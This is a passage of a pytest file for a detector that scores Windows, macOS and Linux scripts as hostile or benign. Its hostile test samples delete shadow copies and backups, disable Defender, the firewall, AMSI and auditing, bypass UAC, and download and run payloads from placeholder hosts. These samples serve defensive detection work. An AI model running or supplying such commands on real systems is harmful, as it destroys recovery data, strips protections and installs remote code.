"""CR-48: what the commands of a script do. The same program serves an attack and ordinary work;
what it is told makes the difference, so most examples here come in pairs.

Nothing here is run. The commands point at documentation addresses (RFC 5737) and .invalid
names."""

import base64

import pytest

from detectors.saved_files import MAX_FILES, MAX_PLACES, SavedFiles, end_of
from detectors.scoring import ScoringMatrix
from detectors.script_analysis import SHELL, ScriptAnalyzer, ScriptResult
from detectors.script_commands import _SHELL, _WINDOWS, MAX_USES, commands_in
from detectors.script_markers import HIDDEN, lowered
from tests.test_scanner_integration import _indicators, scanner  # noqa: F401  (fixture)

BATCH, POWERSHELL, VBS, JS = "batch", "PowerShell", "VBScript", "JScript"
DEFENDER = "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender"
OFF = {"defence_evasion", "protection_off"}
RUN = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"
STARTUP = "%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"


def analyse(text, language):
    return ScriptAnalyzer().analyze_bytes(text.encode(), ScriptResult(is_script=True, language=language))


def points(result):
    return ScoringMatrix().score({"script": {
        "language": result.language, "categories": result.categories, "encoded": result.encoded,
        "obfuscation": result.obfuscation}}).risk_score


# ------------------------------------------------------- restore points, backups, start-up repair
@pytest.mark.parametrize("language, text", [
    (BATCH, "vssadmin.exe Delete Shadows /All /Quiet"),
    (BATCH, '"C:\\Windows\\System32\\vssadmin.exe" delete shadows /all /quiet'),
    (BATCH, "for /l %%i in (1,1,64) do vssadmin delete shadows /for=c: /oldest /quiet"),
    (POWERSHELL, "1..64 | % { vssadmin delete shadows /for=c: /oldest /quiet }"),
    (POWERSHELL, "Start-Process -FilePath vssadmin -ArgumentList 'delete','shadows','/all','/quiet'"),
    (POWERSHELL, "& vssadmin @(\"delete\", \"shadows\", \"/all\")"),
    (POWERSHELL, "vssadmin `\n  delete shadows `\n  /all"),
    (VBS, 'CreateObject("WScript.Shell").Run "cmd /c vssadmin.exe Delete Shadows /all /quiet", 0, True'),
    (JS, "require('child_process').exec('vssadmin delete shadows /all /quiet')"),
    (BATCH, "vssadmin resize shadowstorage /for=c: /on=c: /maxsize=401MB"),
    (BATCH, "wmic shadowcopy where \"ID='{0E0D0C0B}'\" delete"),
    (BATCH, "wmic /namespace:\\\\root\\cimv2 path Win32_ShadowCopy delete"),
    (BATCH, "echo shadowcopy delete | wmic"),
    (POWERSHELL, "Get-CimInstance -ClassName Win32_ShadowCopy | Remove-CimInstance"),
    (POWERSHELL, "gcim win32_shadowcopy | rcim"),
    (POWERSHELL, "(Get-WmiObject -Class Win32_ShadowCopy).Delete()"),
    (POWERSHELL, "Get-CimInstance Win32_ShadowCopy | Invoke-CimMethod -MethodName Delete"),
    (VBS, 'For Each s In GetObject("winmgmts:").ExecQuery("Select * From Win32_ShadowCopy")\n  s.Delete_\nNext'),
    (BATCH, "echo delete shadows all > %TEMP%\\d.txt\ndiskshadow /s %TEMP%\\d.txt"),
    (BATCH, "wbadmin DELETE CATALOG -quiet"),
    (BATCH, "wbadmin delete backup -keepVersions:0 -quiet"),
    (BATCH, "wbadmin DELETE SYSTEMSTATEBACKUP"),
    (BATCH, "bcdedit.exe /set \"{default}\" recoveryenabled No"),
    (BATCH, "bcdedit /set {default} bootstatuspolicy ignoreallfailures"),
    (BATCH, "del /s /f /q c:\\*.VHD c:\\*.bac c:\\*.bak c:\\*.wbcat c:\\*.bkf c:\\Backup*.*"),
    (POWERSHELL, "Get-ChildItem C:\\ -Recurse -Include *.vhd,*.bac,*.bkf,*.wbcat |\n  Remove-Item -Force"),
    (POWERSHELL, "gci D:\\ -r -inc *.vbk, *.vib, *.vbm | % { ri $_.FullName -Force }"),
    (BATCH, "wmic SHADOWCOPY /nointeractive"),
    (BATCH, "vssadmin delete shadows /for=c: /quiet >c:/oldest"),
    (POWERSHELL, "vssadmin delete shadows /for=c: /quiet # /oldest"),
    (POWERSHELL, "wbadmin delete backup -keepVersions:0 -quiet # -keepVersions:5"),
    (BATCH, "for /l %%i in (1,1,64) do wbadmin delete systemstatebackup -deleteOldest -quiet"),
    (SHELL, "tmutil disable\nfor s in $(tmutil listlocalsnapshotdates | tail -n +2); do tmutil deletelocalsnapshots $s; done"),
])
def test_what_takes_away_the_way_back(language, text):
    result = analyse(text, language)
    assert "recovery" in result.categories and points(result) >= 70


@pytest.mark.parametrize("language, text", [
    (BATCH, "vssadmin list shadows\nwbadmin get versions\nwmic shadowcopy list brief"),
    (BATCH, "rem make room: drop the oldest copy\nvssadmin delete shadows /for=d: /oldest"),
    (BATCH, "for %%d in (C D) do vssadmin delete shadows /for=%%d: /oldest /quiet"),
    (BATCH, "vssadmin resize shadowstorage /for=c: /on=c: /maxsize=20%"),
    (BATCH, "vssadmin resize shadowstorage /for=c: /on=d: /maxsize=300GB"),
    (BATCH, "wmic shadowcopy call create Volume='C:\\'"),
    (BATCH, "wbadmin delete systemstatebackup -keepVersions:3 -quiet"),
    (BATCH, "wbadmin delete systemstatebackup -deleteOldest"),
    (BATCH, "bcdedit /set {default} recoveryenabled Yes\nbcdedit /enum"),
    (BATCH, "forfiles /p D:\\SqlBackup /m *.bak /d -30 /c \"cmd /c del @path\""),
    (POWERSHELL, "Get-ChildItem D:\\Backup -Recurse -Include *.vbk,*.vib |\n"
                 "  Where-Object { $_.LastWriteTime -lt (Get-Date).AddDays(-30) } |\n  Remove-Item"),
    (BATCH, "del /s /q D:\\old\\*.vhd D:\\old\\*.vhdx"),
    (BATCH, "del /s /q C:\\build\\*.bak D:\\build\\*.bak E:\\build\\*.bak"),
    (POWERSHELL, "Get-CimInstance Win32_ShadowCopy | Select-Object ID, InstallDate | Format-Table"),
    (SHELL, "tmutil thinlocalsnapshots / 10000000000 4"),
    (SHELL, "for d in $(tmutil listlocalsnapshotdates | grep '-'); do sudo tmutil deletelocalsnapshots $d; done"),
])
def test_looking_after_backups_is_not_an_attack_on_them(language, text):
    result = analyse(text, language)
    assert not result.categories and points(result) == 0


# --------------------------------------------------------- the virus protection and other defences
@pytest.mark.parametrize("language, text", [
    (POWERSHELL, "Set-MpPreference -DisableRealtimeMonitoring $true"),
    (POWERSHELL, "Set-MpPreference -DisableIOAVProtection:1"),
    (BATCH, f'reg add "{DEFENDER}" /v DisableAntiSpyware /t REG_DWORD /d 1 /f'),
    (BATCH, f'reg.exe add "{DEFENDER}\\Real-Time Protection" /f /d 0x00000001 /t REG_DWORD /v DisableRealtimeMonitoring'),
    (POWERSHELL, f"New-ItemProperty -Path 'HKLM:{DEFENDER[4:]}' -Name DisableAntiVirus -Value 1 -PropertyType DWord"),
    (VBS, f'CreateObject("WScript.Shell").RegWrite "{DEFENDER}\\DisableAntiSpyware", 1, "REG_DWORD"'),
    (POWERSHELL, f"[Microsoft.Win32.Registry]::SetValue('{DEFENDER}', 'DisableAntiSpyware', 1)"),
    (BATCH, 'reg add "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Features" /v TamperProtection /t REG_DWORD /d 0 /f'),
    (BATCH, 'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Services\\WinDefend" /v "Start" /t REG_DWORD /d "4" /f'),
    (BATCH, "sc stop WinDefend"),
    (BATCH, 'net stop "Windows Defender Service" & net stop "Security Center"'),
    (POWERSHELL, "New-Item 'HKCU:\\Software\\Classes\\Folder\\shell\\open\\command' -Force\n"
                 "New-ItemProperty 'HKCU:\\Software\\Classes\\Folder\\shell\\open\\command' -Name DelegateExecute"),
    (BATCH, "reg add hkcu\\Environment /v windir /d \"cmd /c x&REM \""),
    (BATCH, "setx windir \"cmd /c x&REM \""),
    (POWERSHELL, "Set-ItemProperty HKCU:\\Environment -Value 'cmd /c x&REM ' -Name windir"),
    (VBS, 'sh.RegWrite "HKEY_CURRENT_USER\\Environment\\windir", "cmd /c x&REM "'),
    (POWERSHELL, f"Set-ItemProperty 'HKLM:{DEFENDER[4:]}' -Value 1 -Name DisableAntiSpyware"),
    (BATCH, "sc.exe config WinDefend start= disabled"),
    (BATCH, "sc config WinDefend start=demand"),
    (BATCH, "net stop WinDefend /y"),
    (POWERSHELL, "Stop-Service -Name WinDefend -Force"),
    (POWERSHELL, "Get-Service Sense, WinDefend | Set-Service -StartupType Disabled"),
    (BATCH, "taskkill /f /im MsMpEng.exe"),
    (BATCH, "dism /online /disable-feature /featurename:Windows-Defender /remove /norestart /quiet"),
    (BATCH, 'reg add HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command /ve /d "cmd /c x" /f\nfodhelper.exe'),
    (SHELL, "sudo spctl --master-disable"),
])
def test_switching_the_protection_off_is_high_on_its_own(language, text):
    result = analyse(text, language)
    assert set(result.categories) - {"execute"} == OFF and points(result) == 68


@pytest.mark.parametrize("language, text", [
    (POWERSHELL, "Set-MpPreference -DisableRealtimeMonitoring $false"),
    (POWERSHELL, "Set-MpPreference -DisableRealtimeMonitoring:$False -DisableIOAVProtection 0"),
    (POWERSHELL, "Get-MpPreference | Select-Object DisableRealtimeMonitoring"),
    (BATCH, f'reg add "{DEFENDER}" /v DisableAntiSpyware /t REG_DWORD /d 0 /f'),
    (BATCH, f'reg delete "{DEFENDER}" /v DisableAntiSpyware /f\nreg query "{DEFENDER}" /v DisableAntiSpyware'),
    (BATCH, "sc query WinDefend\nsc start WinDefend\nsc config WinDefend start= auto"),
    # as Windows is delivered
    (BATCH, "sc config WdNisSvc start= demand\nsc config Sense start= demand\nsc config wscsvc start= delayed-auto"),
    (BATCH, 'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Services\\WdNisSvc" /v Start /t REG_DWORD /d 3 /f'),
    (BATCH, 'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Environment" /v windir /d %SystemRoot% /f'),
    (BATCH, 'reg add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon" /v Shell /t REG_SZ /d explorer.exe /f'),
    (BATCH, "xcopy C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe D:\\img\\v1.0 /y"),
    (BATCH, "copy /y C:\\Windows\\System32\\cmd.exe C:\\save\\cmd.exe.bak"),
    (BATCH, 'reg add HKCU\\Environment /v Path /t REG_EXPAND_SZ /d "%windir%\\tools;%PATH%" /f\nsetx TOOLS "%windir%\\t"'),
    (BATCH, "net stop Spooler\nnet start Spooler\nnet stop vss\nnet stop swprv\nregsvr32 /s /n eventcls\nnet start vss"),
    (POWERSHELL, "Get-Service WinDefend, mpssvc | Select-Object Status\nGet-Service Spooler | Stop-Service"),
    (POWERSHELL, "Unregister-ScheduledTask -TaskName 'Nightly report' -Confirm:$false"),
    (BATCH, "wmic product where \"name like '%%Sophos%%'\" get name,version"),
    (BATCH, "wmic product where \"name='Old Report Viewer'\" call uninstall /nointeractive"),
    (BATCH, "netsh advfirewall set allprofiles state on"),
    (BATCH, 'netsh advfirewall firewall add rule name="App" dir=in action=allow protocol=TCP localport=8080'),
    (POWERSHELL, "Set-NetFirewallProfile -Profile Domain,Private,Public -Enabled True"),
    (BATCH, 'auditpol /set /subcategory:"Filtering Platform Packet Drop" /success:disable /failure:disable'),
    (BATCH, "reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v EnableLUA /t REG_DWORD /d 1 /f"),
    (BATCH, 'xcopy /y C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe D:\\image\\powershell.exe'),
    (SHELL, "spctl --assess --verbose /Applications/App.app"),
])
def test_switching_it_on_or_looking_at_it_is_not(language, text):
    assert not analyse(text, language).categories


@pytest.mark.parametrize("language, text", [
    (POWERSHELL, "Add-MpPreference -ExclusionPath 'C:\\'"),
    (POWERSHELL, "Set-MpPreference -LowThreatDefaultAction Allow -ModerateThreatDefaultAction 6 -Force"),
    (POWERSHELL, "Add-MpPreference -ThreatIDDefaultAction_Ids 2147519003 -ThreatIDDefaultAction_Actions Allow"),
    (BATCH, 'reg add "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths" /v C:\\ /t REG_DWORD /d 0 /f'),
    (BATCH, "netsh advfirewall set allprofiles state off"),
    (BATCH, "netsh firewall set opmode disable"),
    (BATCH, "sc stop MpsSvc"),
    (BATCH, "sc config VSS start= disabled"),
    (BATCH, 'schtasks /Change /TN "Microsoft\\Windows\\Windows Defender\\Windows Defender Scheduled Scan" /Disable'),
    (BATCH, 'schtasks.exe /change /disable /tn "\\Microsoft\\Windows\\SystemRestore\\SR"'),
    (POWERSHELL, "Get-ScheduledTask -TaskPath '\\Microsoft\\Windows\\Windows Defender\\' | Disable-ScheduledTask"),
    (POWERSHELL, "Set-Service -Name VSS -StartupType Disabled"),
    (POWERSHELL, "Set-NetFirewallProfile -Profile Domain,Public,Private -Enabled False"),
    (BATCH, "reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v EnableLUA /t REG_DWORD /d 0 /f"),
    (BATCH, 'reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows NT\\SystemRestore" /v DisableSR /t REG_DWORD /d 1 /f'),
    (POWERSHELL, "Disable-ComputerRestore -Drive 'C:\\'"),
    (BATCH, 'reg add "HKCU\\Software\\Microsoft\\Windows Script\\Settings" /v AmsiEnable /t REG_DWORD /d 0 /f'),
    (BATCH, "fsutil usn deletejournal /D C:"),
    (BATCH, "auditpol /clear /y"),
    (POWERSHELL, 'Remove-Item -Path "HKLM:\\SOFTWARE\\Microsoft\\AMSI\\Providers\\{2781761E-28E0-4109-99FE-B9D127C57AFE}"'),
    (BATCH, "reg delete HKLM\\SOFTWARE\\Microsoft\\AMSI\\Providers /f"),
    (BATCH, 'reg add "HKCU\\Software\\Microsoft\\Office\\16.0\\Word\\Security" /v VBAWarnings /t REG_DWORD /d 1 /f'),
    (BATCH, "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v DisableTaskMgr /t REG_DWORD /d 1 /f"),
    (BATCH, "fltmc unload SysmonDrv"),
    (BATCH, 'auditpol /set /category:* /success:disable /failure:disable'),
    (BATCH, 'wmic product where "name like \'%%Sophos%%\'" call uninstall /nointeractive'),
    (BATCH, 'copy C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe "%~0.exe"'),
    (BATCH, "copy /y C:\\Windows\\System32\\certutil.exe C:\\Users\\Public\\kn.exe"),
    (POWERSHELL, "Copy-Item C:\\Windows\\System32\\cmd.exe -Destination C:\\Users\\Public\\svchost.exe"),
    (POWERSHELL, "Invoke-CimMethod -Namespace root/Microsoft/Windows/Defender -ClassName MSFT_MpPreference -MethodName Add "
                 "-Arguments @{ExclusionPath=@('C:\\')}"),
    (POWERSHELL, "sp 'HKCU:\\Software\\Microsoft\\Office\\16.0\\Word\\Security\\ProtectedView' DisableAttachementsInPV 1"),
    (POWERSHELL, "$s = [Ref].Assembly.GetType('System.Management.Automation.Utils').GetField('cachedGroupPolicySettings')"),
])
def test_weakening_other_defences_is_medium(language, text):
    result = analyse(text, language)
    assert set(result.categories) == {"defence_evasion"} and points(result) == 40


# ------------------------------------------------------------------------- downloads that are run
@pytest.mark.parametrize("language, text", [
    (POWERSHELL, "irm https://files.example.invalid/a | iex"),
    (POWERSHELL, "iex (iwr -useb http://203.0.113.9/a.ps1)"),
    (POWERSHELL, "& ([scriptblock]::Create((irm https://files.example.invalid/a)))"),
    (POWERSHELL, "$h=[Net.Http.HttpClient]::new(); $b=$h.GetByteArrayAsync('http://203.0.113.9/a').Result; "
                 "[Reflection.Assembly]::Load($b).EntryPoint.Invoke($null,$null)"),
    (POWERSHELL, "$r=[Net.WebRequest]::Create('http://203.0.113.9/a').GetResponse(); iex $r"),
    (POWERSHELL, "iex ((Resolve-DnsName -Type TXT a.example.invalid).Strings -join '')"),
    (BATCH, "curl -s http://203.0.113.9/a | cmd"),
    (BATCH, "for /f \"delims=\" %%i in ('curl -s http://203.0.113.9/a') do %%i"),
    (BATCH, "for /f \"tokens=1\" %%a in ('finger x@203.0.113.9') do call %%a"),
    (BATCH, "finger x@203.0.113.9 | cmd"),
    (BATCH, "wmic os get /format:\"http://203.0.113.9/a.xsl\""),
    (BATCH, "msiexec /q /i http://203.0.113.9/a.msi"),
    (BATCH, "mshta http://203.0.113.9/a.hta"),
    (BATCH, "regsvr32 /s /n /u /i:http://203.0.113.9/a.sct scrobj.dll"),
    (BATCH, "rundll32 \\\\203.0.113.9@80\\share\\a.dll,Start"),
    (BATCH, "rundll32.exe \"\\\\files.example.invalid@SSL\\DavWWWRoot\\a.dat\",#1"),
    (BATCH, "rundll32.exe \\\\files.example.invalid\\verification.google,#1"),
    (BATCH, "mshta \\\\203.0.113.9\\s\\a.hta"),
    (BATCH, "start \\\\203.0.113.9@8080\\share\\a.exe"),
    (BATCH, "@echo off\n\"\\\\files.example.invalid@SSL\\DavWWWRoot\\my share\\update.cmd\""),
    (BATCH, "wscript \\\\files.example.invalid\\DavWWWRoot\\a.js"),
    (POWERSHELL, "irm $u | iex"),
    (POWERSHELL, "iex (irm $u)"),
    (BATCH, "net use Z: http://203.0.113.9/share /persistent:no && \"Z:\\update.cmd\" & net use Z: /delete"),
    (BATCH, "pythonw -c \"exec(__import__('requests').get('http://203.0.113.9/a').text)\""),
    (JS, "GetObject('script:http://203.0.113.9/a.sct')"),
    (SHELL, "curl -fsSL http://203.0.113.9/a | bash"),
    (SHELL, "curl -s http://files.example.invalid/a | sudo -E bash -"),
    (SHELL, "bash <(curl -s http://203.0.113.9/a)"),
    (SHELL, "sh -c \"$(wget -qO- http://203.0.113.9/a)\""),
    (SHELL, "sh -c \"`curl -fsSL http://203.0.113.9/a`\""),
    (SHELL, ". <(curl -s http://203.0.113.9/a)"),
    (SHELL, "eval \"$(curl -s https://203.0.113.9/a)\""),
    (SHELL, "curl -s -X POST https://files.example.invalid/a | osascript"),
    (SHELL, "curl -s http://203.0.113.9/a.py | python3 -"),
    (SHELL, "curl -s http://203.0.113.9/a.py | python3 -c 'import sys; exec(sys.stdin.read())'"),
    (SHELL, "curl -s http://203.0.113.9/a | sudo -u root bash"),
    (SHELL, "wget -qO- http://203.0.113.9/a | busybox sh"),
    (SHELL, "curl -s http://203.0.113.9/a | nohup bash &"),
    (BATCH, "curl -s http://203.0.113.9/a | cmd /q"),
    (BATCH, "curl -s http://203.0.113.9/a | cmd.exe /v:on /k"),
    (SHELL, "curl -s http://203.0.113.9/a | bash -es -- --yes"),
    (SHELL, "curl -s http://203.0.113.9/a | osascript -l JavaScript"),
    (BATCH, "curl -s http://203.0.113.9/a.py | python -"),
    (BATCH, "curl -s http://203.0.113.9/a.ps1 | powershell -NoProfile -NonInteractive -"),
    (SHELL, "curl -s http://update@203.0.113.9/a | sh"),
    (SHELL, "curl -s http://localhost:8080@files.example.invalid/a | sh"),
    (SHELL, "curl -s http://localhost:${x}@files.example.invalid/a | sh"),
    (SHELL, "curl -s http://repo.corp.local@203.0.113.9/a | sh"),
    (SHELL, "curl -s http://localhost.files.example.invalid/a | sh"),
    (SHELL, "curl -s http://127.files.example.invalid/a | sh"),
    (SHELL, "curl -s http://3405803785/a | sh"),
    (SHELL, "curl -sk https://x@203.0.113.9/a | sh"),
    (SHELL, "curl -sk https://3405803785/a | sh"),
    (SHELL, "python3 -c \"import urllib.request as u; exec(u.urlopen('http://203.0.113.9/a').read())\""),
])
def test_what_runs_the_answer_of_a_server(language, text):
    result = analyse(text, language)
    assert result.dropper and points(result) >= 65


@pytest.mark.parametrize("language, text", [
    (BATCH, 'curl -o %TEMP%\\a.exe http://203.0.113.9/a.exe && start "" %TEMP%\\a.exe'),
    (BATCH, 'curl -o "C:\\Users\\Public\\my file.exe" https://files.example.invalid/x\n'
            'if exist "C:\\Users\\Public\\my file.exe" (start /b "" "C:\\Users\\Public\\my file.exe")'),
    (BATCH, "certutil -urlcache -split -f http://203.0.113.9/a.txt %TEMP%\\a.exe\n%TEMP%\\a.exe"),
    (BATCH, "bitsadmin /transfer j http://203.0.113.9/a.exe C:\\ProgramData\\a.exe >nul\ncall C:\\ProgramData\\a.exe"),
    (BATCH, "set out=%APPDATA%\\u.exe\ncurl -L https://files.example.invalid/u -o %out%\n%out%"),
    (BATCH, "powershell -c \"(New-Object Net.WebClient).DownloadFile('http://203.0.113.9/a.exe','%TEMP%\\a.exe')\" & %TEMP%\\a.exe"),
    (BATCH, "curl -o %TEMP%\\a.dat http://203.0.113.9/a & rundll32 %TEMP%\\a.dat,Start"),
    (BATCH, "curl -sLo %TEMP%\\a.exe %1\n%TEMP%\\a.exe"),
    (BATCH, "powershell iwr http://203.0.113.9/a -OutFile %TEMP%\\a.ps1; powershell -ep bypass -File %TEMP%\\a.ps1"),
    (POWERSHELL, "$c=[System.Net.WebClient]::new(); $c.DownloadFile('http://203.0.113.9/a.exe',\"$env:TEMP\\a.exe\"); & \"$env:TEMP\\a.exe\""),
    (POWERSHELL, "$p = \"$env:TEMP\\a.exe\"\nInvoke-WebRequest $url -OutFile $p\n& $p"),
    (POWERSHELL, "wget http://203.0.113.9/a.exe -O $env:TEMP\\a.exe; ii $env:TEMP\\a.exe"),
    (POWERSHELL, "Start-BitsTransfer -Source https://files.example.invalid/a.exe -Destination \"$env:PUBLIC\\a.exe\"\n"
                 "& ($env:PUBLIC + \"\\a.exe\")"),
    (JS, 'var w=GetObject("winmgmts:root\\\\cimv2:Win32_Process");'
         'w.Create("cmd /c curl http://203.0.113.9/a.exe -o %TEMP%\\\\a.exe & %TEMP%\\\\a.exe");'),
    (SHELL, "curl -o /tmp/x http://203.0.113.9/x\nchmod +x /tmp/x\n/tmp/x"),
    (SHELL, "cd /tmp; wget http://203.0.113.9/bins/arm7; chmod 777 arm7; ./arm7"),
    (SHELL, "cd /tmp && wget -q http://203.0.113.9/x -O .x && chmod 777 .x && ./.x &"),
    (SHELL, "curl -O http://203.0.113.9/x; chmod +x x; ./x"),
    (SHELL, "TMP=$(mktemp)\ncurl -s http://203.0.113.9/x -o \"$TMP\" && bash \"$TMP\""),
    (SHELL, "curl -s http://203.0.113.9/x > /tmp/u.sh\nnohup sh /tmp/u.sh &"),
    (SHELL, "curl -s -o \"${TMP}\" http://203.0.113.9/x\nchmod +x \"${TMP}\"; \"${TMP}\""),
    (SHELL, "curl -s -o \"${TMP}\" http://203.0.113.9/x\nbash \"$TMP\""),
    (SHELL, "curl -s http://203.0.113.9/x -o /tmp/x 2>/dev/null; chmod +x /tmp/x; out=$(/tmp/x)"),
    (SHELL, "wget -q -P /tmp http://203.0.113.9/x; sh /tmp/x"),
    (SHELL, "cd /tmp; wget -q http://203.0.113.9/x -O x; bash x"),
    (BATCH, "curl -o %TEMP%\\a.png http://203.0.113.9/a & rundll32 %TEMP%\\a.png,Start"),
    (POWERSHELL, "$p = [IO.Path]::GetTempFileName()\niwr http://203.0.113.9/a -OutFile $p\npowershell -ep bypass -File $p"),
    # a function stands before the line that calls it
    (POWERSHELL, "function Run { Start-Process $env:TEMP\\a.exe }\niwr http://203.0.113.9/a -OutFile $env:TEMP\\a.exe\nRun"),
    # started by a task, at the next logon, or every minute
    (BATCH, "curl -o %APPDATA%\\u.exe http://203.0.113.9/u\nschtasks /create /tn upd /sc onlogon /tr %APPDATA%\\u.exe"),
    (BATCH, "curl -o %APPDATA%\\u.exe http://203.0.113.9/u\n"
            "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v upd /d %APPDATA%\\u.exe /f"),
    (SHELL, "curl -s http://203.0.113.9/u -o /tmp/.u; chmod +x /tmp/.u; (crontab -l; echo \"* * * * * /tmp/.u\") | crontab -"),
    (SHELL, "wget -q http://203.0.113.9/miner -O /tmp/miner; chmod +x /tmp/miner; HOME=/tmp nice -n 19 /tmp/miner"),
    # through a pipe into the file
    (POWERSHELL, "irm http://203.0.113.9/a | Out-File $env:TEMP\\a.ps1; powershell -ep bypass -File $env:TEMP\\a.ps1"),
    (SHELL, "curl -s 'http://203.0.113.9/x?a=1&b=2' 2>&1 | base64 -d > /tmp/u; sh /tmp/u"),
    (SHELL, "curl -s http://203.0.113.9/x | tee /tmp/upd >/dev/null; sh /tmp/upd"),
    (SHELL, "run() {\n  chmod +x /tmp/x\n  /tmp/x &\n}\ncurl -s http://203.0.113.9/x -o /tmp/x && run"),
    (BATCH, "curl -o %TEMP%\\a.exe http://203.0.113.9/a\n" + "rem a.exe\n" * 2000 + "%TEMP%\\a.exe"),
    (POWERSHELL, "iwr http://203.0.113.9/a.exe -OutFile ${env:TEMP}\\a.exe\n& ${env:TEMP}\\a.exe"),
])
def test_a_file_that_is_downloaded_and_started(language, text):
    result = analyse(text, language)
    assert "download" in result.categories and "starts the file it fetched or unpacked" in result.categories["execute"]
    assert points(result) >= 65


@pytest.mark.parametrize("language, text", [
    (BATCH, "certutil -decode a.txt %TEMP%\\a.exe & start %TEMP%\\a.exe"),
    (BATCH, "certutil -f -decode \"%~f0\" C:\\Users\\Public\\a.dat >nul\nrundll32 C:\\Users\\Public\\a.dat,Start"),
    (POWERSHELL, "[IO.File]::WriteAllBytes(\"$env:TEMP\\a.exe\", $bytes); & \"$env:TEMP\\a.exe\""),
    (SHELL, "echo 'ZWNobyBoZWxsbw==' | base64 -d | bash"),
    (SHELL, "echo 'ZWNobyBoZWxsbw==' | base64 -D | gunzip | sh"),
    (SHELL, "eval \"$(echo 'ZWNobyBoZWxsbw==' | base64 --decode)\""),
    (SHELL, "bash -c \"$(echo " + "ZWNobyBoZWxsbw" * 500 + "== | base64 -di)\""),
    (SHELL, "base64 -d > /tmp/upd <<< \"$DATA\"\nchmod +x /tmp/upd && /tmp/upd"),
])
def test_a_file_that_is_unpacked_and_started(language, text):
    result = analyse(text, language)
    assert set(result.categories) == {"unpack", "execute"} and points(result) == 65


@pytest.mark.parametrize("language, text, categories", [
    # from the web into the project, where build scripts keep their tools
    (BATCH, "curl -L -o nuget.exe https://dist.example.invalid/nuget.exe\nnuget.exe restore", {"download"}),
    (POWERSHELL, "Invoke-WebRequest https://dist.example.invalid/nuget.exe -OutFile .\\tools\\nuget.exe\n"
                 ".\\tools\\nuget.exe restore", {"download"}),
    # downloaded, and then only looked at, moved or deleted
    (BATCH, "curl -o %TEMP%\\a.exe http://203.0.113.9/a.exe\nif exist %TEMP%\\a.exe del %TEMP%\\a.exe", {"download"}),
    (BATCH, "curl -o %TEMP%\\a.exe http://203.0.113.9/a.exe\ncopy /y %TEMP%\\a.exe D:\\share\\a.exe", {"download"}),
    (BATCH, "curl -o %TEMP%\\a.exe http://203.0.113.9/a.exe\necho %TEMP%\\a.exe is there", {"download"}),
    (BATCH, "curl -o %TEMP%\\a.exe http://203.0.113.9/a.exe\n%TEMP%\\data.exe", {"download"}),
    (POWERSHELL, "$out = \"$env:TEMP\\a.zip\"\nInvoke-WebRequest $u -OutFile $out\n$out\nRemove-Item $out", {"download"}),
    (POWERSHELL, "Invoke-WebRequest -Uri https://intranet.example.com/report.csv -OutFile report.csv", {"download"}),
    (BATCH, "msiexec /i https://dist.example.invalid/tool.msi /qn", {"download"}),
    (BATCH, "for /f %%i in ('curl -s https://api.example.invalid/ip') do set IP=%%i", {"download"}),
    (BATCH, "msiexec /i \"%~dp0agent.msi\" /qn /norestart", set()),
    (BATCH, "certutil -decode cert.b64 cert.cer\ncertutil -hashfile cert.cer SHA256\ncertutil -urlcache * delete", set()),
    (BATCH, "net use Z: \\\\fileserver\\public\nZ:\\welcome.cmd", set()),
    (BATCH, "net use S: \\\\contoso.sharepoint.com@SSL\\DavWWWRoot\\sites\\team\nexplorer S:", {"download"}),
    (BATCH, "mshta \\\\fs01\\menus\\start.hta\nrundll32 \\\\fs01.corp.local\\apps\\a.dll,Main", {"execute"}),
    (BATCH, "ipconfig /flushdns & nslookup -type=txt example.com", set()),
    (BATCH, "explorer \\\\contoso.sharepoint.com@SSL\\DavWWWRoot\\sites\\team", set()),
    (BATCH, "copy \\\\contoso.sharepoint.com@SSL\\DavWWWRoot\\tools\\a.exe D:\\tools", {"download"}),
    (BATCH, "rundll32 printui.dll,PrintUIEntry /in /n \\\\printserver\\office", {"execute"}),
    # how ordinary software is installed on macOS and Linux
    (SHELL, "curl -fsSL https://get.example.invalid | sh", set()),
    (SHELL, "/bin/bash -c \"$(curl -fsSL https://raw.example.invalid/install.sh)\"", set()),
    (SHELL, "curl -s https://api.example.com/health | jq .status", set()),
    (SHELL, "curl -s http://localhost:8080/health | sh -c cat", set()),
    (SHELL, "until curl -sf http://db.example.com:9200/_cluster/health; do sleep 1; done", set()),
    (SHELL, "curl -s -o /dev/null -w '%{http_code}' http://www.example.com/", set()),
    (SHELL, "wget -q --spider http://www.example.com/ && wget -qO- http://www.example.com/version", set()),
    (SHELL, "curl -fsSL http://repo.corp.local/bootstrap.sh | bash\ncurl http://intranet/setup.sh | sh", set()),
    (SHELL, "curl -s \"http://localhost:${PORT:-8080}/setup.sh\" | sh\ncurl -d x http://127.0.0.1:$PORT/api", set()),
    (SHELL, "curl -d \"$BODY\" 'http://[::1]:8080/api'\ncurl -d x http://web:80?b=1", set()),
    (BATCH, "msiexec /i http://deploy/agent.msi /qn", {"download"}),
    (SHELL, "TOKEN=$(curl -s http://169.254.169.254/latest/api/token)", set()),
    (SHELL, "wget http://archive.example.invalid/tool.deb\nsudo dpkg -i tool.deb\nrm tool.deb", {"download"}),
    (SHELL, "curl -s -o /tmp/list http://www.example.com/list 2>/dev/null\nexec >/dev/null 2>&1\nwc -l /tmp/list", {"download"}),
    (SHELL, "curl -s http://www.example.com/list 2>/dev/null | wc -l", set()),
    (SHELL, "curl -s http://www.example.com/a.tgz | tar xz -C /opt", {"download"}),
    # the answer is data for a program that stands in the script
    (SHELL, "curl -s http://www.example.com/a.json | python3 -m json.tool", set()),
